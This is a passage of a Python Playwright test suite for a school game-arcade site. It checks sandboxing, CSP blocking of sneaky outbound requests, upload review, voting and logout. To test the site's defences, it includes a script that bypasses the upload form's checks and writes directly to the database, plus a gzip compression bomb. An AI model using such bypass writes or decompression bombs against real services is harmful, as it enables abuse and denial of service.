    check('惡意作品：不能把頁面帶去別的網址', v.url == BASE + '/play.html?id=003', v.url)
    check('惡意作品：不能偽造別的遊戲的存檔', saved(v, '001') == '{"score":"3"}' and saved(v, 'preview:x') is None and saved(v, '003') is None,
          [saved(v, '001'), saved(v, 'preview:x'), saved(v, '003')])

    n_games = 3
    if BIG:
        t.click('#directAdd')
        t.wait_for_selector('#editDlg[open]')
        t.set_input_files('#editFile', BIG)
        t.wait_for_selector('#editFileInfo:not([hidden])')
        big_title = t.input_value('#eTitle')
        t.fill('#eCls', '資一甲')
        t.fill('#eSeat', '10')
        t.fill('#eName', '大檔案')
        t.fill('#eNick', '恐龍')
        t.click('#editSave')
        wait_toast(t, '已上架 No. 004', timeout=90000)
        n_games = 4
        meta = json.loads(fs_get(t, 'games/004')['json'])
        print('   真實遊戲：原始 %d 位元組，壓縮後 %d 位元組，%d 塊，%s' % (meta['size'], meta['stored'], meta['chunks'], meta['enc']))
        check('真實遊戲：壓縮後存放，比原檔小', meta['enc'] == 'gzip' and meta['stored'] < meta['size'], meta)
        v.goto(BASE + '/play.html?id=004')
        fr = game_frame(v)
        fr.wait_for_selector('canvas', timeout=30000)
        v.wait_for_timeout(1500)
        check('真實遊戲：在隔離區內正常執行（有畫面）', fr.locator('canvas').count() > 0 and fr.evaluate('document.body.innerText.trim().length') > 0 and v.inner_text('#title') == big_title)
        btn = fr.get_by_role('button', name='開始遊戲')
        if btn.count():
            before = fr.evaluate('document.body.innerText')
            btn.first.click()
            for _ in range(5):
                v.keyboard.press('ArrowUp')
                v.wait_for_timeout(400)
            check('真實遊戲：可以開始並持續運作', fr.evaluate('document.body.innerText') != before)
        v.wait_for_timeout(800)
        check('真實遊戲：存檔由外層保存', (saved(v, '004') or '{}') != '{}', (saved(v, '004') or '')[:120])

    item(t, '#games', 'No. 003').locator('button:text-is("刪除")').click()
    wait_toast(t, '已刪除 No. 003')
    n_games -= 1
    lobby(v, n_games)
    check('刪除後大廳少一個，內容也讀不到', '壞壞的遊戲' not in cards(v) and fs_get(v, 'games/003/chunks/1_0')['ok'] is False)
    check('刪掉的編號不會再用（下一個是 %03d）' % (n_games + 2), json.loads(fs_get(t, 'config/state')['json'])['nextId'] == n_games + 2, fs_get(t, 'config/state'))

    # ═════════ 上架之後的防護 ═════════
    def direct_add(name, html, title):
        t.click('#directAdd')
        t.wait_for_selector('#editDlg[open]')
        t.set_input_files('#editFile', files=html_file(name, html))
        t.wait_for_selector('#editFileInfo:not([hidden])')
        t.fill('#eTitle', title)
        t.fill('#eCls', '資一甲')
        t.fill('#eSeat', '11')
        t.fill('#eName', '測試員')
        t.fill('#eNick', '測試')
        t.click('#editSave')
        wait_toast(t, '《' + title + '》', timeout=60000)
        return re.search(r'No\. (\d+)', t.inner_text('#toast')).group(1)

    def remove_game(gid):
        item(t, '#games', 'No. ' + gid).locator('button:text-is("刪除")').click()
        wait_toast(t, '已刪除 No. ' + gid)

    # 連到很多外部網站的檔案：確認視窗要把每一個都列出來，不能只列前幾個
    many_hosts = ['h%d.arcade-test.invalid' % i for i in range(1, 10)]
    g_many = direct_add('many.html', doc('很多網站', ''.join('<img src="https://%s/a.png" alt="">' % h for h in many_hosts)
                                         + '<script src="https://cdn.jsdelivr.net/npm/x@1/x.js"></script>'), '很多網站')
    vet_many = [m for m in asked.get('老師', []) if '《很多網站》' in m]
    check('老師放上會連外部網站的檔案：確認視窗把每一個網站都列出來，常見的程式庫來源另外列',
          len(vet_many) == 1 and all(h in vet_many[0] for h in many_hosts) and '9 個外部網站' in vet_many[0]
          and 'cdn.jsdelivr.net' in vet_many[0], vet_many)
    remove_game(g_many)

    g_probe = direct_add('probe.html', PROBE, '探針')
    v.goto(BASE + '/play.html?id=' + g_probe)
    fr = game_frame(v)
    check('試玩頁：作品上方一直有一行提醒（這是同學做的作品，不要輸入真實的帳號密碼）',
          v.is_visible('#caution') and '不要在裡面輸入任何真實的帳號或密碼' in v.inner_text('#caution')
          and v.evaluate("document.querySelector('#stage iframe') !== null"), v.inner_text('#caution'))
    fr.wait_for_function("document.getElementById('out').textContent.includes('\"done\":true')", timeout=15000)
    out = json.loads(fr.inner_text('#out'))
    print('   探針看到的：', json.dumps(out, ensure_ascii=False))
    check('連線白名單：沒寫在檔案裡的網站，各種連法都被擋下', out.get('fetch') == 'BLOCKED'
          and any(b.startswith('connect-src') and 'sneak.arcade-test.invalid' in b for b in out['blocked'])
          and any(b.startswith('img-src') and 'sneak.arcade-test.invalid' in b for b in out['blocked']), out)
    check('連線白名單：檔案裡有寫出來的網站不擋', not any('img.arcade-test.invalid' in b for b in out['blocked']), out)
    check('WebRTC 已拿掉', out.get('rtc') == 'undefined', out)
    check('作品自己產生的內嵌網頁全部被拿掉，裡面的程式沒有機會執行', out.get('frames') == 0 and out.get('len') == 0 and 'child' not in out, out)
    v.wait_for_timeout(10000)
    check('正常執行的作品不會被誤判成卡死（開著 10 秒以上）', v.locator('iframe').count() == 1 and not shown(v, '#msg'))
    # 作品真的跳出對話框的情況不在這裡測：自動化工具接著的時候，隔離區裡的作品一跳對話框 Edge 就整個當掉
    # （不接自動化工具則完全正常）。那一段改由 tests/dialogs.py 在不接自動化工具的情況下驗證。
    remove_game(g_probe)

    g_freeze = direct_add('freeze.html', BAD['freeze'], '卡住的作品')
    check('老師放上會卡死的檔案：一樣會先被告知', any('《卡住的作品》沒有通過自動檢查' in m and '卡住沒有回應' in m for m in asked.get('老師', [])), asked.get('老師', [])[-1:])
    v.goto(BASE + '/play.html?id=' + g_freeze)
    v.wait_for_function("document.getElementById('msg').textContent.includes('沒有回應，已經停止')", timeout=30000)
    check('試玩時作品卡死：自動停掉並說明，試玩頁本身還能操作', v.locator('iframe').count() == 0 and v.evaluate('1 + 1') == 2 and v.is_visible('#restart') and v.is_visible('#back'))
    v.click('#restart')
    v.wait_for_selector('iframe')
    check('停掉之後可以按「重新開始」再試一次', not shown(v, '#msg'))
    remove_game(g_freeze)

    g_nav = direct_add('nav.html', BAD['nav'], '跳走的作品')
    v.goto(BASE + '/play.html?id=' + g_nav)
    v.wait_for_function("document.getElementById('msg').textContent.includes('想把畫面換成別的網頁')", timeout=20000)
    check('試玩時作品想跳去別的網頁：擋下並停掉，整個頁面還在原地', v.url == BASE + '/play.html?id=' + g_nav and v.locator('iframe').count() == 0)
    remove_game(g_nav)
    lobby(v, n_games)

    # 學生繞過交作品頁的檢查，直接把內容寫進資料庫（改過的網頁或自己寫程式都做得到）
    smuggle = """async ([title, html, slot, bomb]) => {
      const A = window.Arcade, db = A.db, s = await A.getSession();
      let packed;
      if (bomb) {
        // 壓縮炸彈：存起來只有幾十 KB，解開是 40 MB
        const gz = new Uint8Array(await new Response(new Blob([new Uint8Array(40 * 1024 * 1024)]).stream().pipeThrough(new CompressionStream('gzip'))).arrayBuffer());
        packed = { enc: 'gzip', size: 1000, stored: gz.length, parts: [gz] };
      } else packed = await A.pack(new TextEncoder().encode(html));
      const id = s.key + '_' + slot, stamp = A.FV.serverTimestamp();
      const batch = db.batch();
      batch.set(db.doc('submissions/' + id), { key: s.key, uid: A.auth.currentUser.uid, classId: s.classId, cls: s.cls, seat: 8, name: '繞過檢查', mode: 'nick', nick: '路人',
        title, desc: '', file: 'x.html', size: packed.size, stored: packed.stored, chunks: packed.parts.length, enc: packed.enc,
        status: 'uploading', updated: stamp, rev: 1, note: '', gameId: '', created: stamp });
      batch.update(db.doc('quota/' + s.classId), { n: A.FV.increment(1), last: id });
      await batch.commit();
      for (let i = 0; i < packed.parts.length; i++) await db.doc('submissions/' + id + '/chunks/' + i).set({ data: A.FBlob.fromUint8Array(packed.parts[i]) });
      await db.doc('submissions/' + id).update({ status: 'pending', updated: A.FV.serverTimestamp() });
      return [id, packed.stored];
    }"""
    sm1 = a.evaluate(smuggle, ['偷渡的作品', BAD['sneak'], 1, False])
    sm2 = a.evaluate(smuggle, ['壓縮炸彈', '', 2, True])
    print('   壓縮炸彈：存放 %d 位元組，解開 40 MB' % sm2[1])
    t.click('.tab[data-tab=review]')
    t.click('#reload')
    wait_toast(t, '已更新')
    check('繞過檢查寫進來的作品，一樣會出現在待審清單', t.locator('#subs .item').count() == 2, t.inner_text('#subs'))
    item(t, '#subs', '偷渡的作品').locator('button:text-is("核准上架")').click()
    t.wait_for_selector('#rejectDlg[open]', timeout=45000)
    note = t.input_value('#rejectNote')
    check('核准時以實際內容再檢查一次：沒通過就不能上架，並直接帶出退回原因', '自動檢查沒有通過' in note and 'sneak.arcade-test.invalid' in note
          and fs_list(t, 'games')['n'] == n_games, note)
    t.click('#rejectForm button[type=submit]')
    wait_toast(t, '已退回《偷渡的作品》')
    rbomb = item(t, '#subs', '壓縮炸彈')
    rbomb.locator('button:text-is("預覽")').click()
    t.wait_for_selector('#previewDlg[open]')
    pvf = None
    for _ in range(100):
        pvf = next((f for f in t.frames if 'play.html?sub=' in f.url), None)
        if pvf:
            break
        t.wait_for_timeout(100)
    pvf.wait_for_function("document.getElementById('title').textContent === '載入失敗'", timeout=30000)
    check('壓縮炸彈：預覽時解到超過上限就停，不會把瀏覽器撐爆', '超過 5.0 MB 的上限' in pvf.inner_text('#msg') and pvf.locator('iframe').count() == 0, pvf.inner_text('#msg'))
    t.click('#previewClose')
    rbomb.locator('button:text-is("核准上架")').click()
    wait_toast(t, '超過 5.0 MB 的上限')
    check('壓縮炸彈：核准不了', fs_list(t, 'games')['n'] == n_games and '等待審核' in rbomb.inner_text())
    rbomb.locator('button:text-is("刪除")').click()
    wait_toast(t, '已刪除')
    t.select_option('#subFilter', 'all')
    item(t, '#subs', '偷渡的作品').locator('button:text-is("刪除")').click()
    wait_toast(t, '已刪除')
    t.select_option('#subFilter', 'pending')
    a.reload()
    a.wait_for_selector('#app:not([hidden])')
    check('清掉之後學生 A 只剩原本那一件', a.locator('#mine .item').count() == 1, a.inner_text('#mine'))
    t.click('.tab[data-tab=games]')

    # 學生 A 交更新版：沿用同一個編號
    a.reload()
    a.wait_for_selector('#app:not([hidden])')
    check('老師改過的名稱，學生那邊也跟著更新', '超級點點樂' in a.inner_text('#mine'), a.inner_text('#mine'))
    a.locator('#mine button', has_text='交更新版').click()
    check('交更新版：表單帶出的是老師改過的名稱', a.input_value('#title') == '超級點點樂', a.input_value('#title'))
    a.set_input_files('#file', fx('a.html'))
    a.wait_for_selector('#fileInfo:not([hidden])')
    a.click('#send')
    wait_toast(a, '新版已送出')
    v.goto(BASE + '/play.html?id=001')
    fr = game_frame(v)
    fr.wait_for_selector('#ver')
    check('更新版審核前，大廳仍是原本的版本', fr.inner_text('#ver') == 'A2')
    t.click('.tab[data-tab=review]')
    t.click('#reload')
    wait_toast(t, '已更新')
    ru = item(t, '#subs', '超級點點樂')
    check('老師看得出這是 No. 001 的更新版', 'No. 001 的更新版' in ru.inner_text(), ru.inner_text())
    ru.locator('button:text-is("核准上架")').click()
    wait_toast(t, '已上架 No. 001')
    v.goto(BASE + '/play.html?id=001')
    fr = game_frame(v)
    fr.wait_for_selector('#ver')
    check('核准更新版後：同一個編號換成新內容，作品數不變，老師改的名稱沒有被蓋回去',
          fr.inner_text('#ver') == 'A1' and fs_list(t, 'games')['n'] == n_games and v.inner_text('#title') == '超級點點樂', [fs_list(t, 'games'), v.inner_text('#title')])

    # ═════════ 遮蔽與排序 ═════════
    t.click('.tab[data-tab=settings]')
    t.select_option('#mask', 'author')
    wait_toast(t, '作者顯示已改為「遮蔽作者」')
    lobby(v, n_games)
    site = fs_get(v, 'config/site')['json']
    check('遮蔽作者：大廳與公開資料都沒有作者，班級還在', '小林' not in site and '陳小華' not in site and '資一甲' in site
          and v.inner_text('#maskNote') == '目前不顯示作者。' and '小林' not in v.inner_text('#grid'), site)
    t.select_option('#mask', 'all')
    wait_toast(t, '作者顯示已改為「遮蔽作者與班級」')
    lobby(v, n_games)
    site = fs_get(v, 'config/site')['json']
    check('遮蔽作者與班級：公開資料連班級都沒有，班級篩選鈕消失', '資一' not in site and v.locator('#classes .chip').count() == 0
          and v.inner_text('#maskNote') == '目前不顯示作者與班級。', site)
    t.click('.tab[data-tab=games]')
    check('遮蔽中：老師頁仍看得到完整資料，並標示遮蔽中', '林同學' in t.inner_text('#games') and '遮蔽中' in t.inner_text('#games'))
    t.click('.tab[data-tab=settings]')
    t.select_option('#mask', 'none')
    wait_toast(t, '作者顯示已改為「正常顯示」')
    lobby(v, n_games)
    check('取消遮蔽後作者與班級回來', '小林' in v.inner_text('#grid') and v.locator('#classes .chip').count() == 3, v.inner_text('#grid'))
    t.select_option('#sort', 'title')
    wait_toast(t, '大廳排序已改為「依名稱」')
    lobby(v, n_games)
    titles = cards(v)
    want = v.evaluate("l => l.slice().sort((a, b) => a.localeCompare(b, 'zh-Hant'))", titles)
    check('依名稱排序', titles == want, titles)

    # ═════════ 投票 ═════════
    t.select_option('#voteMax', '1')
    wait_toast(t, '每人可投 1 票')
    t.click('#voteToggle')
    wait_toast(t, '已開放投票')
    check('老師頁顯示投票開放中', '開放中' in t.inner_text('#voteState') and t.inner_text('#voteToggle') == '關閉投票')

    la = open_page(cA, '學生A', BASE + '/index.html')
    la.wait_for_function("n => document.querySelectorAll('.vote').length === n", arg=n_games)
    la.wait_for_function("document.getElementById('voteText').textContent.includes('你已投 0 票')")
    check('開放投票後大廳出現投票按鈕；輸入過代碼的學生直接可以投', '每人 1 票' in la.inner_text('#voteText') and not shown(la, '#voteJoin'), la.inner_text('#voteText'))
    la.locator('.card', has_text='超級點點樂').locator('.vote').click()
    wait_toast(la, '已投票')
    check('投票後按鈕變成已投、顯示票已用完', la.locator('.card', has_text='超級點點樂').locator('.vote').get_attribute('aria-pressed') == 'true'
          and '票已用完' in la.inner_text('#voteText'), la.inner_text('#voteText'))
    la.locator('.card', has_text='打磚塊').locator('.vote').click()
    wait_toast(la, '已經用完')
    check('超過每人票數：投不進去', la.locator('.vote[aria-pressed=true]').count() == 1)

    lobby(v, n_games)
    v.wait_for_selector('#voteJoin:not([hidden])')
    v.locator('.card', has_text='打磚塊').locator('.vote').click()
    v.wait_for_selector('#codeDlg[open]')
    v.fill('#codeInput', 'NOPE22')
    v.click('#codeOk')
    v.wait_for_selector('#codeErr:not([hidden])')
    check('沒有代碼不能投：錯的代碼被擋下', '找不到這個代碼' in v.inner_text('#codeErr') and v.locator('.vote[aria-pressed=true]').count() == 0)
    v.fill('#codeInput', codes_b[0])
    v.click('#codeOk')
    wait_toast(v, '已投票')
    check('輸入代碼後接著完成剛才那一票', v.locator('.card', has_text='打磚塊').locator('.vote').get_attribute('aria-pressed') == 'true')

    lb = open_page(cB, '學生B', BASE + '/index.html')
    lb.wait_for_function("n => document.querySelectorAll('.vote').length === n", arg=n_games)
    lb.locator('.card', has_text='打磚塊').locator('.vote').click()
    wait_toast(lb, '已投票')
    # 同一組個人代碼換一個瀏覽器再投：還是同一張票
    cB2 = ctx()
    lb2 = open_page(cB2, '學生B第二台', BASE + '/index.html')
    lb2.wait_for_function("n => document.querySelectorAll('.vote').length === n", arg=n_games)
    lb2.locator('.card', has_text='超級點點樂').locator('.vote').click()
    lb2.wait_for_selector('#codeDlg[open]')
    lb2.fill('#codeInput', codes_b[1])
    lb2.click('#codeOk')
    lb2.wait_for_function("document.getElementById('voteText').textContent.includes('票已用完')")
    check('每人一組的代碼換裝置：看得到已經投過的票，不能多投', lb2.locator('.card', has_text='打磚塊').locator('.vote').get_attribute('aria-pressed') == 'true'
          and lb2.locator('.vote[aria-pressed=true]').count() == 1)
    # 共用的電腦：投完票按「離開」，下一個人要輸入自己的代碼
    check('輸入過代碼後，投票列出現「離開」', shown(lb2, '#voteLeave') and not shown(lb2, '#voteJoin'))
    lb2.click('#voteLeave')
    lb2.wait_for_selector('#voteJoin:not([hidden])')
    check('大廳按「離開」：回到要輸入代碼的狀態，畫面上不再顯示前一個人投的票', not shown(lb2, '#voteLeave') and lb2.locator('.vote[aria-pressed=true]').count() == 0
          and '你已投' not in lb2.inner_text('#voteText') and lb2.evaluate("firebase.auth().currentUser === null"), lb2.inner_text('#voteText'))
    lb2.close()

    t.click('#tally')
    t.wait_for_selector('#tallyTable:not([hidden])')
    rows = [r.all_inner_texts() for r in [t.locator('#tallyBody tr').nth(i).locator('td') for i in range(t.locator('#tallyBody tr').count())]]
    check('計票：打磚塊 2 票第一名、超級點點樂 1 票，共 3 人', rows[0][2] == '打磚塊' and rows[0][5] == '2' and rows[0][0] == '1'
          and rows[1][2] == '超級點點樂' and rows[1][5] == '1' and '共 3 人投票' in t.inner_text('#tallyInfo'), rows)
    check('票單只有 3 張（每人一張）', fs_list(t, 'votes')['n'] == 3, fs_list(t, 'votes'))
    check('訪客看不到票數（還沒公布）', '票' not in ''.join(v.locator('.card-foot .votes').all_inner_texts()) and '"results":{}' in fs_get(v, 'config/site')['json'])
    t.click('#publishResults')
    wait_toast(t, '已公布結果到大廳')
    lobby(v, n_games)
    first = v.locator('.card').first.inner_text()
    check('公布後：大廳依票數排序並顯示票數與投票人數', '打磚塊' in first and '2 票' in first and '投票結果已公布，共 3 人投票。' in v.inner_text('#voteText'), [first, v.inner_text('#voteText')])

    la.locator('.card', has_text='超級點點樂').locator('.vote').click()
    wait_toast(la, '已取消這一票')
    la.locator('.card', has_text='打磚塊').locator('.vote').click()
    wait_toast(la, '已投票')
    check('可以改票', la.locator('.card', has_text='打磚塊').locator('.vote').get_attribute('aria-pressed') == 'true' and la.locator('.vote[aria-pressed=true]').count() == 1)

    t.click('#voteToggle')
    wait_toast(t, '已關閉投票')
    la.locator('.card', has_text='打磚塊').locator('.vote').click()
    wait_toast(la, '投票沒有成功')
    check('關閉後，還開著舊頁面的學生也投不進去', True)
    la.reload()
    la.wait_for_function("n => document.querySelectorAll('.card').length === n", arg=n_games)
    check('關閉後大廳沒有投票按鈕，公布的結果還在', la.locator('.vote').count() == 0 and la.locator('.card-foot .votes').count() == n_games)
    t.click('#publishResults')
    wait_toast(t, '已收回公布的結果')
    lobby(v, n_games)
    check('收回後大廳不再顯示票數，公開資料裡也沒有', v.locator('.card-foot').count() == 0 and not shown(v, '#voteBar') and '"results":{}' in fs_get(v, 'config/site')['json'])

    t.click('#voteReset')
    wait_toast(t, '已開始新的一輪')
    check('新的一輪：舊票全部清掉', fs_list(t, 'votes')['n'] == 0)
    t.click('#voteToggle')
    wait_toast(t, '已開放投票')
    la.reload()
    la.wait_for_function("document.getElementById('voteText').textContent.includes('你已投 0 票')")
    check('新的一輪：學生的票數歸零，可以重新投', la.locator('.vote[aria-pressed=true]').count() == 0)
    la.locator('.card', has_text='打磚塊').locator('.vote').click()
    wait_toast(la, '已投票')
    t.click('#tally')
    t.wait_for_function("document.getElementById('tallyInfo').textContent.includes('共 1 人投票')")
    t.click('#voteToggle')
    wait_toast(t, '已關閉投票')
    la.close()
    lb.close()

    # ═════════ 收件開關、重設代碼、刪除 ═════════
    t.click('.tab[data-tab=classes]')
    pA = '.panel[data-cls="資一甲"]'
    check('班級面板顯示已收件數', '已收 1 件' in t.inner_text(pA), t.inner_text(pA))
    t.click(pA + ' button:text-is("關閉收件")')
    wait_toast(t, '資一甲 已關閉收件')
    a.reload()
    a.wait_for_selector('#app:not([hidden])')
    check('關閉收件：學生看到提示、不能交也不能重交，但看得到自己的作品', shown(a, '#closedNote') and not shown(a, '#formPanel')
          and a.locator('#mine .item').count() == 1 and a.locator('#mine button').count() == 0, a.inner_text('#mine'))
    t.click(pA + ' button:text-is("開放收件")')
    wait_toast(t, '資一甲 已開放收件')
    t.click(pA + ' button:text-is("重設代碼")')
    wait_toast(t, '資一甲 的代碼已重設')
    code_a2 = t.inner_text(pA + ' .code.big')
    check('重設後是新的代碼', CODE6.match(code_a2) and code_a2 != code_a, [code_a, code_a2])
    a.reload()
    a.wait_for_selector('#gate:not([hidden])')
    check('重設代碼後，學生要重新輸入', not shown(a, '#app'))
    a.fill('#code', code_a)
    a.click('#joinBtn')
    a.wait_for_selector('#joinErr:not([hidden])')
    check('舊代碼不能用了', '找不到這個代碼' in a.inner_text('#joinErr'))
    a.fill('#code', code_a2)
    a.click('#joinBtn')
    a.wait_for_selector('#app:not([hidden])')
    check('同一台裝置用新代碼進來，之前交的作品還在', a.locator('#mine .item').count() == 1 and shown(a, '#formPanel'))

    row2 = t.locator(pB + ' tbody tr', has_text='2 號')
    row2.locator('button:text-is("重設")').click()
    wait_toast(t, '已重設 2 號的代碼')
    new_b = t.locator(pB + ' table .code').all_inner_texts()
    check('重設單一學生：只有那一位的代碼變了', new_b[0] == codes_b[0] and new_b[2] == codes_b[2] and new_b[1] != codes_b[1], [codes_b, new_b])
    b.reload()
    b.wait_for_selector('#gate:not([hidden])')
    b.fill('#code', codes_b[1])
    b.click('#joinBtn')
    b.wait_for_selector('#joinErr:not([hidden])')
    check('被重設的學生：舊代碼不能用了', '找不到這個代碼' in b.inner_text('#joinErr') and not shown(b, '#app'))
    b.fill('#code', new_b[1])
    b.click('#joinBtn')
    b.wait_for_selector('#app:not([hidden])')
    check('被重設的學生：用新代碼進來，之前交的作品還在，可以交更新版', b.inner_text('#who') == '資一乙　2 號'
          and b.locator('#mine .item').count() == 1 and '打磚塊' in b.inner_text('#mine')
          and b.locator('#mine button', has_text='交更新版').count() == 1, b.inner_text('#mine'))
    check('代碼被老師重設之後：這台電腦記住的座號與姓名已經清掉', b.evaluate("localStorage.getItem('arcade:me')") is None)
    # 放一筆「別人留下來的」記錄：表單不能把它帶出來
    b.evaluate("localStorage.setItem('arcade:me', JSON.stringify({ key: 'p_other_9', seat: 9, name: '別的同學', nick: '路人', mode: 'nick' }))")
    b.reload()
    b.wait_for_selector('#app:not([hidden])')
    check('記住的資料不是這個人的：表單不帶入', b.input_value('#name') == '' and b.input_value('#nick') == '', [b.input_value('#name'), b.input_value('#nick')])
    # 換成這個人自己的記錄：會帶入
    b.evaluate("k => localStorage.setItem('arcade:me', JSON.stringify({ key: k, seat: 2, name: '陳小華', nick: '', mode: 'real' }))", me_b['key'])
    b.reload()
    b.wait_for_selector('#app:not([hidden])')
    check('記住的資料是這個人的：表單帶入', b.input_value('#name') == '陳小華', b.input_value('#name'))
    answers['老師'] = ['2']
    t.click(pB + ' button:text-is("增加人數")')
    wait_toast(t, '已增加 2 組代碼')
    check('增加人數：座號接著排', t.locator(pB + ' tbody tr').count() == 5 and '5 號' in t.locator(pB + ' tbody tr').last.inner_text())
    t.click(pB + ' button:text-is("改成全班共用一組")')
    wait_toast(t, '資一乙 已改成全班共用一組代碼')
    check('切換驗證方式：變成一組班級代碼', bool(CODE6.match(t.inner_text(pB + ' .code.big'))) and fs_list(t, 'codes')['n'] == 2, fs_list(t, 'codes'))
    t.click(pB + ' button:text-is("刪除班級")')
    wait_toast(t, '已刪除 資一乙')
    check('刪除班級：代碼一起失效，學生作品保留', t.locator('#classes .panel').count() == 1 and fs_list(t, 'codes')['n'] == 1 and fs_list(t, 'submissions')['n'] == 2)

    t.click('.tab[data-tab=review]')
    t.select_option('#subFilter', 'all')
    check('「全部」可以看到已處理的作品', t.locator('#subs .item').count() == 2 and '已上架' in t.inner_text('#subs'))
    item(t, '#subs', '超級點點樂').locator('button:text-is("刪除")').click()
    wait_toast(t, '已刪除')
    a.reload()
    a.wait_for_selector('#app:not([hidden])')
    lobby(v, n_games)
    check('刪除學生交的那一筆：學生端清空，已上架的作品不受影響', shown(a, '#mineEmpty') and '超級點點樂' in cards(v), cards(v))

    # ═════════ 共用電腦：離開 ═════════
    check('離開之前：這台電腦還記著座號與姓名', '陳小華' in (b.evaluate("localStorage.getItem('arcade:me')") or ''))
    b.evaluate("window.__sameDocument = true")
    b.click('#leave')
    b.wait_for_function("!window.__sameDocument && !document.getElementById('gate').hidden")
    check('按「離開」：回到輸入代碼的畫面，記住的姓名清掉，匿名身分也登出', not shown(b, '#app') and b.evaluate("localStorage.getItem('arcade:me')") is None
          and b.evaluate("firebase.auth().currentUser === null"))
    check('按「離開」之後整頁重新載入：頁面裡找不到前一個人的姓名', '陳小華' not in b.evaluate("document.documentElement.innerHTML"))
    b.reload()
    b.wait_for_selector('#gate:not([hidden])')
    check('離開之後重新整理：仍然要輸入代碼，看不到前一個人的東西', not shown(b, '#app') and fs_list(b, 'submissions')['ok'] is False)

    # ═════════ 老師：關掉的分頁又被打開 ═════════
    def no_student_data(page):
        # 登出之後，學生的姓名和代碼都不該還留在頁面裡（只是藏起來不算）
        html = page.evaluate("document.documentElement.innerHTML")
        return not any(x in html for x in ['陳小華', '林同學', code_a2])

    t.reload()
    t.wait_for_selector('#app:not([hidden])')
    check('老師頁重新整理：不用重新登入', shown(t, '#app') and not no_student_data(t))
    # 模擬「離開這一頁已經是兩分鐘前的事」：瀏覽器還原關掉的分頁時就是這樣
    t.evaluate("window.addEventListener('pagehide', () => sessionStorage.setItem('arcade:left', String(Date.now() - 120000)))")
    t.reload()
    t.wait_for_function("document.getElementById('gateText').textContent.includes('重新開啟')", timeout=30000)
    check('關掉的分頁隔一陣子又被打開：不沿用原本的登入，要重新登入', not shown(t, '#app') and t.is_visible('#login')
          and fs_list(t, 'submissions')['ok'] is False and no_student_data(t))
    google(t, 't1', 't1@mail.tncvs.tn.edu.tw')
    t.wait_for_selector('#app:not([hidden])')

    # ═════════ 老師：閒置自動登出 ═════════
    t.clock.install()
    t.clock.fast_forward(29 * 60 * 1000)
    t.wait_for_timeout(25000)
    check('閒置 29 分鐘：還沒登出', shown(t, '#app'))
    t.clock.fast_forward(2 * 60 * 1000)
    t.wait_for_function("document.getElementById('gateText').textContent.includes('超過 30 分鐘沒有操作')", timeout=40000)
    check('閒置超過 30 分鐘：自動登出並說明，資料讀不到', not shown(t, '#app') and t.is_visible('#login') and fs_list(t, 'submissions')['ok'] is False)
    check('閒置登出後整頁重新載入：頁面裡不留學生的姓名和代碼', no_student_data(t))
    google(t, 't1', 't1@mail.tncvs.tn.edu.tw')
    t.wait_for_selector('#app:not([hidden])')

    t.evaluate("window.__sameDocument = true")
    t.click('#logout')
    t.wait_for_function("!window.__sameDocument && document.getElementById('gateTitle').textContent === '老師登入' && !document.getElementById('gate').hidden")
    check('登出後回到登入畫面，資料讀不到', not shown(t, '#app') and fs_list(t, 'submissions')['ok'] is False
          and t.inner_text('#gateText') == '請用學校的 Google 帳號登入。')
    check('登出後整頁重新載入，頁面裡不留學生資料；並提醒共用電腦要把 Google 帳號也登出', no_student_data(t) and shown(t, '#gateHint'))

    # 這些是瀏覽器擋下壞作品時留下的訊息，是預期中的：
    #   Unsafe attempt to initiate navigation／Content Security Policy／Refused to：擋下帶走頁面、擋下連線
    #   ERR_NAME_NOT_RESOLVED／ERR_BLOCKED_BY_CSP／ERR_FAILED：測試用的網域本來就不存在
    #   太多對話框：守門程式中斷狂跳對話框的迴圈
    expected = ['permission', 'Unsafe attempt to initiate navigation', 'Content Security Policy', 'Refused to',
                'ERR_NAME_NOT_RESOLVED', 'ERR_BLOCKED_BY_CSP', 'ERR_FAILED', '太多對話框']
    noise = {k: [l for l in v2 if not any(e.lower() in l.lower() for e in expected)] for k, v2 in logs.items()}
    noise = {k: v2 for k, v2 in noise.items() if v2}
    check('過程中沒有非預期的錯誤訊息', not noise, noise)
    for c in [cT, cT2, cA, cB, cV]:
        c.close()

bad = [n for n, ok in results if not ok]
print('\n總計 %d 項，通過 %d，失敗 %d' % (len(results), len(results) - len(bad), len(bad)))
for n in bad:
    print('  FAIL:', n)
sys.exit(1 if bad else 0)
